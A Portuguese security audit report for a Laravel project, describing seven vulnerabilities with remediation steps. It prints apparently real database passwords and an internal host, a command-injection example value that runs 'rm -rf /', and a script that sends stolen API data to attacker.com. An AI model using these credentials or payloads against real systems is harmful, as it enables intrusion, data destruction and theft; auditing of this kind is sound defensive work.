# docs/security-audit.md - Auditoria de Segurança

## Resumo Executivo

Foi realizada uma auditoria de segurança abrangente do projeto SistemaIntegrado. Foram identificadas **7 vulnerabilidades significativas**, sendo **3 CRÍTICAS** e **4 ALTAS**, com potencial para comprometimento total do sistema em produção.

**Status:** ⛔ **REQUER AÇÃO IMEDIATA**

---

## Sumário de Vulnerabilidades

| # | Severidade | Arquivo | Linhas | Vulnerabilidade | Confiança |
|---|-----------|---------|--------|-----------------|-----------|
| 1 | 🔴 CRÍTICA | config/database.php | 60-67 | Credenciais SQL Server hardcoded | 10/10 |
| 2 | 🔴 CRÍTICA | .env | Múltiplas | Credenciais MySQL em git | 10/10 |
| 3 | 🔴 CRÍTICA | .env + compose.yaml | Múltiplas | APP_DEBUG=true em produção | 10/10 |
| 4 | 🟠 ALTA | app/Http/Livewire/Devices/ShowDevices.php | 16-17 | Shell Command Injection | 9/10 |
| 5 | 🟠 ALTA | config/cors.php | 18-21 | CORS mal configurado | 8/10 |
| 6 | 🟠 ALTA | .env.docker.example | 3-4 | APP_DEBUG e APP_KEY vazio | 9/10 |
| 7 | 🟡 MÉDIA | compose.yaml | 11 | APP_DEBUG hardcoded | 8/10 |

---

## Análise Detalhada

### 1️⃣ Vulnerabilidade #1: Credenciais SQL Server Hardcoded

**Severidade:** 🔴 CRÍTICA  
**Confiança:** 10/10  
**Arquivo:** `config/database.php` (linhas 60-67)

#### Descrição

Credenciais de banco de dados SQL Server estão hardcoded em arquivo de configuração com senha em plaintext:

```php
// config/database.php - INSEGURO
'sqlsrv' => [
    'driver' => 'sqlsrv',
    'host' => '192.168.254.250',
    'database' => 'BASE_UBA',
    'username' => 'sa',  // ❌ Usuário admin
    'password' => 'Ult2*.0',  // ❌ Senha em plaintext
],
```

#### Impacto

- 🔓 **Acesso total ao banco de dados** via conta administrativa (sa)
- 🔓 **Acesso a todos os dados sensíveis** (clientes, operações, histórico)
- 🔓 **Possibilidade de modificação/exclusão de dados**
- 🔓 **Acesso à rede interna** (IP 192.168.254.250)

#### Risco

| Ator | Risco |
|------|-------|
| Desenvolvedor com acesso a repo | Acesso completo ao banco de produção |
| Alguém com git history | Histórico de commits expõe credenciais |
| Deployment automático | Credenciais espalhadas em todos os servidores |

#### Remediação

```php
// ✅ SEGURO - Use variáveis de ambiente
'sqlsrv' => [
    'driver' => 'sqlsrv',
    'host' => env('DB_SQL_HOST', 'localhost'),
    'database' => env('DB_SQL_DATABASE'),
    'username' => env('DB_SQL_USERNAME'),
    'password' => env('DB_SQL_PASSWORD'),
],
```

**Passos:**
1. Remover credenciais de config/database.php
2. Adicionar ao .env (não commitar)
3. Adicionar ao .env.example como placeholder
4. **Rotacionar credenciais SQL Server imediatamente**
5. Auditar logs de acesso ao banco

---

### 2️⃣ Vulnerabilidade #2: Credenciais MySQL em Git

**Severidade:** 🔴 CRÍTICA  
**Confiança:** 10/10  
**Arquivo:** `.env` (commited no repositório)

#### Descrição

Arquivo `.env` está versionado no git com credenciais reais em plaintext:

```bash
# .env - INSEGURO
DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=SistemaIntegrado
DB_USERNAME=root
DB_PASSWORD=Admin@123           # ❌ Senha root
DB_ROOT_PASSWORD=Admin@123      # ❌ Root password em plaintext
APP_KEY=base64:y4o8pEGEIwu/... # ❌ Chave de encriptação
```

#### Impacto

- 🔓 **Acesso root do MySQL** para qualquer pessoa com acesso ao repo
- 🔓 **Chave de encriptação do Laravel** exposta (pode descriptografar dados sensíveis)
- 🔓 **Histórico de git** permanentemente contém credenciais
- 🔓 **Forks e clones** herdam as credenciais

#### Verificação de Dano

```bash
# Credenciais estão no histórico de git
git log --all --full-history -- .env
git log -S "Admin@123" --all

# Encontradas em N commits
# Precisa fazer rewrite de história
```

#### Remediação Imediata

```bash
# 1. Remover .env do git
git rm --cached .env
echo ".env" >> .gitignore
git commit -m "Remove .env from git history (security)"

# 2. Criar .env.example seguro
cp .env .env.example
# Remover valores reais de .env.example
sed -i 's/=.*/=/' .env.example

# 3. Rotacionar credenciais
# - Mudar senha root MySQL
# - Regenerar APP_KEY
php artisan key:generate

# 4. Limpar histórico (URGENTE)
# Usar git-filter-repo ou BFG
git filter-repo --path .env --invert-paths
# Ou para múltiplos commits:
# bfg --delete-files .env

# 5. Force push (se possível) ou comunicar ao time
# ⚠️ Coordenar com time - afeta todos os clones
```

**Passos de Longo Prazo:**
1. Auditar quem acessou o repositório
2. Mudar credenciais de todos os serviços expostos
3. Rever logs de acesso ao banco
4. Implementar secret management (Vault, etc)

---

### 3️⃣ Vulnerabilidade #3: APP_DEBUG=true em Produção

**Severidade:** 🔴 CRÍTICA  
**Confiança:** 10/10  
**Arquivo:** `.env` + `compose.yaml`

#### Descrição

Debug mode está habilitado em múltiplas configurações:

```bash
# .env
APP_ENV=production  # ❌ Produção!
APP_DEBUG=true      # ❌ Debug ativo!
```

```yaml
# compose.yaml
environment:
  APP_DEBUG: "true"  # ❌ Hardcoded!
```

#### Impacto - O que é Exposto

Quando `APP_DEBUG=true`, a seguinte informação é acessível:

```
1. Stack Traces Completos
   - Nomes de arquivos e linhas exatas
   - Caminhos do servidor (/home/leonardo/projects/...)
   - Código-fonte visível nos traces

2. Variáveis de Ambiente
   - DB_PASSWORD, DB_ROOT_PASSWORD
   - APP_KEY para descriptografar dados
   - API tokens e chaves externas

3. Consultas SQL
   - Queries executadas com parâmetros
   - Padrão de banco de dados exposto
   - Oportunidade para SQL injection

4. Configuração
   - Versões de bibliotecas
   - Caminho absoluto de arquivos
   - Estrutura de diretórios

5. Dados Sensíveis
   - Valores de cookies/sessions
   - Form data enviados
   - Tokens de autenticação
```

#### Cenário de Ataque

```
1. Usuário acessa rota inexistente ou causa erro
2. Laravel exibe erro 500 com debug info
3. Atacante vê:
   - APP_KEY (pode descriptografar dados)
   - DB_PASSWORD (acesso completo)
   - Estrutura de código
   - Versões de bibliotecas vulneráveis
4. Ataque direcionado usando essa informação
```

#### Remediação Imediata

```bash
# .env
APP_ENV=production
APP_DEBUG=false      # ✅ DESLIGAR!

# Garantir que logging está configurado
# config/logging.php deve ter single/stack channel
```

```yaml
# compose.yaml - remover ou condicionar
environment:
  # APP_DEBUG: "true"  # ❌ Remover
  # OU condicionar:
  APP_DEBUG: "${APP_DEBUG:-false}"
```

**Verificação:**
```bash
# Verificar que debug está desligado
php artisan tinker
>>> config('app.debug')
=> false

# Testar erro
curl https://seu-site.com/rota-inexistente
# ✅ Deve mostrar erro genérico, NÃO debug info
```

---

### 4️⃣ Vulnerabilidade #4: Shell Command Injection

**Severidade:** 🟠 ALTA  
**Confiança:** 9/10  
**Arquivo:** `app/Http/Livewire/Devices/ShowDevices.php` (linhas 16-17)

#### Descrição

Código executa comandos shell com entrada não sanitizada:

```php
// INSEGURO - Concatenação direta
$output = exec("ping -c 1 -W 1 " . $device->ip_address);

// INSEGURO - Sem escapar
$command = "ping -n 1 -w 1 " . $device->ip_address;
$result = exec($command);
```

#### Ataque Possível

Se um atacante conseguir modificar `$device->ip_address`:

```php
// IP normal:
$device->ip_address = "192.168.1.1"
// Resultado: ping -c 1 -W 1 192.168.1.1 ✅ OK

// IP malicioso:
$device->ip_address = "192.168.1.1; rm -rf /"
// Resultado: ping -c 1 -W 1 192.168.1.1; rm -rf /  ❌ DESASTRE!

// Ou:
$device->ip_address = "192.168.1.1 && whoami > /tmp/whoami.txt"
// Executa whoami em background
```

#### Impacto

- 🔓 **Execução de comandos arbitrários** no servidor
- 🔓 **Acesso a dados** do servidor
- 🔓 **Modificação/exclusão de arquivos**
- 🔓 **Acesso a outras aplicações** no mesmo servidor
- 🔓 **Pivot para rede interna**

#### Remediação

```php
// ✅ BOM - Escapar argumento
$output = exec("ping -c 1 -W 1 " . escapeshellarg($device->ip_address));

// ✅ MELHOR - Usar array com escapamento automático
$descriptorspec = array(
    1 => array("pipe", "w"),
    2 => array("pipe", "w")
);
$process = proc_open(
    "ping -c 1 -W 1 " . escapeshellarg($device->ip_address),
    $descriptorspec,
    $pipes
);

// ✅ MELHOR AINDA - Usar biblioteca ao invés de exec
// Use: https://github.com/spatie/ping
// ou outro wrapper seguro
```

**Código Seguro Completo:**

```php
// app/Http/Livewire/Devices/ShowDevices.php

public function checkDeviceStatus($deviceId)
{
    $device = Device::findOrFail($deviceId);
    
    // Validar IP antes de usar
    if (!filter_var($device->ip_address, FILTER_VALIDATE_IP)) {
        return ['status' => 'invalid_ip'];
    }
    
    // Usar escapeshellarg
    $ip = escapeshellarg($device->ip_address);
    $output = shell_exec("ping -c 1 -W 1 $ip 2>&1");
    
    return ['status' => 'online'];
}
```

---

### 5️⃣ Vulnerabilidade #5: CORS Misconfigured

**Severidade:** 🟠 ALTA  
**Confiança:** 8/10  
**Arquivo:** `config/cors.php` (linhas 18-21)

#### Descrição

CORS está configurado com wildcard permitindo qualquer origem:

```php
// config/cors.php - INSEGURO
return [
    'paths' => ['api/*'],
    'allowed_origins' => ['*'],           // ❌ TUDO!
    'allowed_methods' => ['*'],           // ❌ TUDO!
    'allowed_headers' => ['*'],           // ❌ TUDO!
    'supports_credentials' => false,
];
```

#### Ataque Possível

```html
<!-- Em site malicioso: evil.com -->
<script>
  fetch('https://seu-site.com/api/users', {
    method: 'GET',
    credentials: 'include'
  })
  .then(r => r.json())
  .then(data => {
    // Enviar dados para atacante
    fetch('https://attacker.com/steal?data=' + JSON.stringify(data))
  })
</script>

<!-- Se usuário estiver logado no seu site, 
     dados serão expostos para qualquer origem! -->
```

#### Impacto

- 🔓 **CSRF Attacks** - Sites maliciosos fazem requisições em seu nome
- 🔓 **Data Exfiltration** - Dados públicos expostos a qualquer origem
- 🔓 **API Abuse** - Qualquer site pode usar sua API

#### Remediação

```php
// config/cors.php - SEGURO
return [
    'paths' => ['api/*'],
    
    // ✅ Específicas, não wildcard
    'allowed_origins' => [
        env('APP_URL'),
        'https://seu-dominio.com.br',
        'https://app.seu-dominio.com.br',
    ],
    
    // ✅ Apenas métodos necessários
    'allowed_methods' => ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
    
    // ✅ Apenas headers necessários
    'allowed_headers' => [
        'Content-Type',
        'Authorization',
        'Accept',
        'Origin',
    ],
    
    'supports_credentials' => true,
];
```

**Ou baseado em ambiente:**

```php
'allowed_origins' => array_filter(explode(',', env('CORS_ALLOWED_ORIGINS', ''))),
```

```bash
# .env
CORS_ALLOWED_ORIGINS=https://seu-site.com,https://app.seu-site.com
```

---

### 6️⃣ Vulnerabilidade #6: Docker Config Inseguro

**Severidade:** 🟠 ALTA  
**Confiança:** 9/10  
**Arquivo:** `.env.docker.example` (linhas 3-4)

#### Descrição

Exemplo do Docker tem configurações inseguras:

```bash
# .env.docker.example - INSEGURO
APP_DEBUG=true      # ❌ Debug ligado!
APP_KEY=            # ❌ Vazio!
```

#### Impacto

- 🔓 Desenvolvedores podem usar isso como template
- 🔓 Container em produção com debug ativo
- 🔓 Sem chave de encriptação funcional

#### Remediação

```bash
# .env.docker.example - SEGURO
APP_DEBUG=false
APP_KEY=base64:PLACEHOLDER_GENERATE_WITH_artisan_key_generate
# ^ Adicionar nota ao dev: execute `php artisan key:generate`

# Ou adicionar arquivo de documentação:
# README.Docker.md com instruções
```

---

### 7️⃣ Vulnerabilidade #7: APP_DEBUG Hardcoded no Compose

**Severidade:** 🟡 MÉDIA  
**Confiança:** 8/10  
**Arquivo:** `compose.yaml` (linha 11)

#### Descrição

```yaml
# compose.yaml - INSEGURO
services:
  app:
    environment:
      APP_DEBUG: "true"  # ❌ Hardcoded!
```

#### Remediação

```yaml
# compose.yaml - SEGURO
services:
  app:
    environment:
      APP_DEBUG: ${APP_DEBUG:-false}  # ✅ Com default seguro
```

Ou remover completamente e deixar vir de `.env`.

---

## Priorização de Remediação

### Fase 1 - URGENTE (Hoje/Amanhã)

**Executar na seguinte ordem:**

1. **Rotacionar credenciais:**
   - [ ] Mudar senha root MySQL
   - [ ] Mudar senha sa SQL Server
   - [ ] Regenerar APP_KEY

2. **Desabilitar debug:**
   - [ ] Setar `APP_DEBUG=false` em produção
   - [ ] Verificar compose.yaml
   - [ ] Desabilitar em .env.docker.example

3. **Remover credenciais de git:**
   - [ ] Executar `git filter-repo`
   - [ ] Comunicar ao time
   - [ ] Fazer force push

### Fase 2 - IMPORTANTE (Esta semana)

4. **Usar variáveis de ambiente:**
   - [ ] Mover credenciais para .env
   - [ ] Atualizar config/database.php
   - [ ] Adicionar .env.example

5. **Corrigir CORS:**
   - [ ] Especificar origens permitidas
   - [ ] Usar variáveis de ambiente
   - [ ] Testar

6. **Corrigir Shell Injection:**
   - [ ] Adicionar escapeshellarg
   - [ ] Ou usar biblioteca de ping segura
   - [ ] Adicionar testes

### Fase 3 - IMPORTANTE (Próximas 2 semanas)

7. **Implementar secret management:**
   - [ ] Laravel Vault ou similar
   - [ ] Rotação de secrets
   - [ ] Auditoria de acesso

8. **Adicionar segurança em camadas:**
   - [ ] WAF (Web Application Firewall)
   - [ ] Rate limiting
   - [ ] Monitoramento

---

## Checklist de Implementação

```
REMEDIAÇÃO DE SEGURANÇA

Credenciais:
  [ ] Rotacionar MySQL root password
  [ ] Rotacionar SQL Server sa password
  [ ] Regenerar APP_KEY
  [ ] Remover .env de git history
  [ ] Criar .env.example seguro

Debug Mode:
  [ ] APP_DEBUG=false em .env
  [ ] APP_DEBUG=false em compose.yaml
  [ ] Verificar logging configurado
  [ ] Testar erro em produção

CORS:
  [ ] Especificar origens permitidas
  [ ] Testar com curl
  [ ] Documentar no AGENTS.md

Shell Injection:
  [ ] Adicionar escapeshellarg
  [ ] Adicionar testes
  [ ] Code review

Longo Prazo:
  [ ] Implementar secret management
  [ ] Adicionar WAF
  [ ] Auditoria de segurança regular
  [ ] Treinamento de segurança
```

---

## Padrões de Segurança (Para AGENTS.md)

Adicionar ao AGENTS.md:

### Credenciais e Secrets

✅ **SEMPRE:**
```php
// Use variáveis de ambiente
'password' => env('DB_PASSWORD'),
'api_key' => env('THIRD_PARTY_API_KEY'),
```

❌ **NUNCA:**
```php
// Hardcoded
'password' => 'actual_password',
// Commited
// File .env versionado
```

### Debug Mode

✅ **SEMPRE:**
```php
'APP_DEBUG' => env('APP_DEBUG', false),
```

❌ **NUNCA:**
```php
'APP_DEBUG' => true,
```

### Shell Execution

✅ **SEMPRE:**
```php
// Escapar argumentos
exec("ping -c 1 " . escapeshellarg($ip));
// Ou usar biblioteca
// Ou usar array em proc_open
```

❌ **NUNCA:**
```php
// Concatenação direta
exec("ping -c 1 " . $user_input);
// raw/whereRaw sem parametrização
```

### CORS

✅ **SEMPRE:**
```php
'allowed_origins' => [
    env('APP_URL'),
    'https://trusted-domain.com'
],
```

❌ **NUNCA:**
```php
'allowed_origins' => ['*'],
```

---

## Próximas Ações

### Imediato (Hoje)

1. [ ] Ler este documento com o time
2. [ ] Comunicar com DevOps/SysAdmin
3. [ ] Começar rotação de credenciais
4. [ ] Desabilitar APP_DEBUG

### Esta Semana

5. [ ] Remover .env de git history
6. [ ] Implementar mudanças de segurança
7. [ ] Testar em staging
8. [ ] Deploy em produção

### Próximas Semanas

9. [ ] Implementar secret management
10. [ ] Adicionar WAF
11. [ ] Treinamento de segurança
12. [ ] Auditoria de segurança regular

---

## Referências

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Laravel Security](https://laravel.com/docs/security)
- [PHP Security](https://www.php.net/manual/en/security.php)
- [git-filter-repo](https://github.com/newren/git-filter-repo)
- [BFG Repo-Cleaner](https://rtyley.github.io/bfg-repo-cleaner/)

---

**Auditoria Realizada:** 2026-11-28  
**Status:** ⛔ REQUER AÇÃO IMEDIATA  
**Próxima Auditoria:** Após remediação completa  
**Auditoria Periódica:** Trimestral
